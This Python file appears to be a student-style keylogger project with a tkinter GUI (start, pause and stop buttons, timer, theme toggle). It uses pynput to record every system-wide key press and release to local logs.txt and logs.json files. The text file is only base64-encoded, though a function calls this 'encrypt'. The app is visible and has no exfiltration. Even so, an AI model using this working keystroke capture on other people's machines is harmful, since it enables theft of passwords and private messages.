import tkinter as tk
from tkinter import Label, Button
from pynput import keyboard
import json, os, threading, base64
from datetime import datetime
import winsound

# ---------------- PATHS ----------------
BASE_DIR = os.path.dirname(__file__)
JSON_FILE = os.path.join(BASE_DIR, "logs.json")
TXT_FILE = os.path.join(BASE_DIR, "logs.txt")
RAIN_SOUND = os.path.join(BASE_DIR, "rain.wav")

# ---------------- STATE ----------------
key_list = []
running = False
listener = None
key_count = 0

elapsed_seconds = 0
timer_running = False
timer_paused = False

dark_mode = True
sound_playing = True

# ---------------- HELPERS ----------------
def now():
    return datetime.now().strftime("%Y-%m-%d %H:%M:%S")

def encrypt(text):
    return base64.b64encode(text.encode()).decode()

def save_files(line):
    with open(TXT_FILE, "a", encoding="utf-8") as f:
        f.write(line + "\n")
    with open(JSON_FILE, "w", encoding="utf-8") as f:
        json.dump(key_list, f, indent=4)

# ---------------- BACKGROUND SOUND ----------------
def play_rain_sound():
    if os.path.exists(RAIN_SOUND):
        winsound.PlaySound(
            RAIN_SOUND,
            winsound.SND_FILENAME | winsound.SND_LOOP | winsound.SND_ASYNC
        )

def stop_rain_sound():
    winsound.PlaySound(None, winsound.SND_PURGE)

# ---------------- GRADIENT ----------------
def draw_gradient(c1, c2):
    canvas.delete("grad")
    w = root.winfo_width()
    h = root.winfo_height()

    r1, g1, b1 = root.winfo_rgb(c1)
    r2, g2, b2 = root.winfo_rgb(c2)

    for i in range(h):
        r = int(r1 + (r2 - r1) * i / h) >> 8
        g = int(g1 + (g2 - g1) * i / h) >> 8
        b = int(b1 + (b2 - b1) * i / h) >> 8
        canvas.create_line(
            0, i, w, i,
            fill=f"#{r:02x}{g:02x}{b:02x}",
            tags="grad"
        )

def on_resize(event):
    if dark_mode:
        draw_gradient("#0f2027", "#2c5364")
    else:
        draw_gradient("#c9d6ff", "#e2e2e2")

# ---------------- TIMER ----------------
def update_timer():
    global elapsed_seconds
    if timer_running and not timer_paused:
        elapsed_seconds += 1
        h = elapsed_seconds // 3600
        m = (elapsed_seconds % 3600) // 60
        s = elapsed_seconds % 60
        timer_label.config(text=f"⏱ {h:02d}:{m:02d}:{s:02d}")
    root.after(1000, update_timer)

# ---------------- KEYBOARD ----------------
def on_press(key):
    global key_count
    if not running:
        return

    key_count += 1
    counter_label.config(text=f"Keys Pressed: {key_count}")

    entry = {"event": "Pressed", "key": str(key), "time": now()}
    key_list.append(entry)
    save_files(encrypt(f"[{entry['time']}] Pressed: {entry['key']}"))

def on_release(key):
    if not running:
        return

    entry = {"event": "Released", "key": str(key), "time": now()}
    key_list.append(entry)
    save_files(encrypt(f"[{entry['time']}] Released: {entry['key']}"))

# ---------------- CONTROLS ----------------
def start_keylogger():
    global running, listener, timer_running, timer_paused, elapsed_seconds
    if running:
        return

    running = True
    timer_running = True
    timer_paused = False
    elapsed_seconds = 0

    status_label.config(text="Status: Running", fg="#00ff9c")

    listener = keyboard.Listener(on_press=on_press, on_release=on_release)
    listener.start()

def stop_keylogger():
    global running, listener, timer_running, key_count, elapsed_seconds
    running = False
    timer_running = False
    key_count = 0
    elapsed_seconds = 0

    status_label.config(text="Status: Stopped", fg="#ff5c5c")
    counter_label.config(text="Keys Pressed: 0")
    timer_label.config(text="⏱ 00:00:00")

    if listener:
        listener.stop()
        listener = None

def pause_resume_timer():
    global timer_paused
    if not timer_running:
        return

    timer_paused = not timer_paused
    status_label.config(
        text="Status: Paused" if timer_paused else "Status: Running",
        fg="#ffd166" if timer_paused else "#00ff9c"
    )

# ---------------- THEME ----------------
def toggle_theme():
    global dark_mode
    dark_mode = not dark_mode

    if dark_mode:
        draw_gradient("#0f2027", "#2c5364")
        card.config(bg="#0b1c26")
        fg = "white"
        theme_btn.config(text="🌞 Light Mode")
    else:
        draw_gradient("#c9d6ff", "#e2e2e2")
        card.config(bg="#ffffff")
        fg = "#000000"
        theme_btn.config(text="🌙 Dark Mode")

    for w in [title_label, status_label, timer_label, counter_label]:
        w.config(bg=card["bg"], fg=fg)

# ---------------- BUTTON STYLE ----------------
def hover(btn, hover_color):
    btn.bind("<Enter>", lambda e: btn.config(bg=hover_color))
    btn.bind("<Leave>", lambda e: btn.config(bg=btn.default_bg))

def styled_button(text, bg):
    btn = Button(
        card,
        text=text,
        font=("Segoe Print", 10),
        width=20,
        bg=bg,
        fg="white",
        relief="flat",
        bd=0
    )
    btn.default_bg = bg
    hover(btn, "#1e90ff")
    btn.pack(pady=7)
    return btn

# ---------------- GUI ----------------
root = tk.Tk()
root.title("Keylogger Project")
root.state("zoomed")
root.minsize(380, 520)

canvas = tk.Canvas(root, highlightthickness=0)
canvas.pack(fill="both", expand=True)

root.bind("<Configure>", on_resize)

draw_gradient("#0f2027", "#2c5364")

card = tk.Frame(canvas, bg="#0b1c26")
card.place(relx=0.5, rely=0.5, anchor="center", width=320, height=460)

title_label = Label(
    card,
    text="🗝 KEYtoKEYLOGGER",
    font=("Segoe Print", 16, "bold"),
    bg=card["bg"],
    fg="white"
)
title_label.pack(pady=20)

status_label = Label(
    card,
    text="Status: Stopped",
    font=("Segoe Print", 10),
    bg=card["bg"],
    fg="#ff5c5c"
)
status_label.pack()

timer_label = Label(
    card,
    text="⏱ 00:00:00",
    font=("Segoe Print", 11),
    bg=card["bg"],
    fg="white"
)
timer_label.pack(pady=6)

counter_label = Label(
    card,
    text="Keys Pressed: 0",
    font=("Segoe Print", 10),
    bg=card["bg"],
    fg="white"
)
counter_label.pack(pady=6)

start_btn = styled_button("▶ Start Keylogger", "#00b894")
start_btn.config(command=lambda: threading.Thread(
    target=start_keylogger, daemon=True).start())

pause_btn = styled_button("⏸ Pause / Resume", "#fbc531")
pause_btn.config(command=pause_resume_timer)

stop_btn = styled_button("⏹ Stop Keylogger", "#d63031")
stop_btn.config(command=stop_keylogger)

theme_btn = styled_button("🌞 Light Mode", "#0984e3")
theme_btn.config(command=toggle_theme)

# ▶ START RAIN SOUND
threading.Thread(target=play_rain_sound, daemon=True).start()

update_timer()
root.mainloop()

# ▶ STOP SOUND ON EXIT
stop_rain_sound()
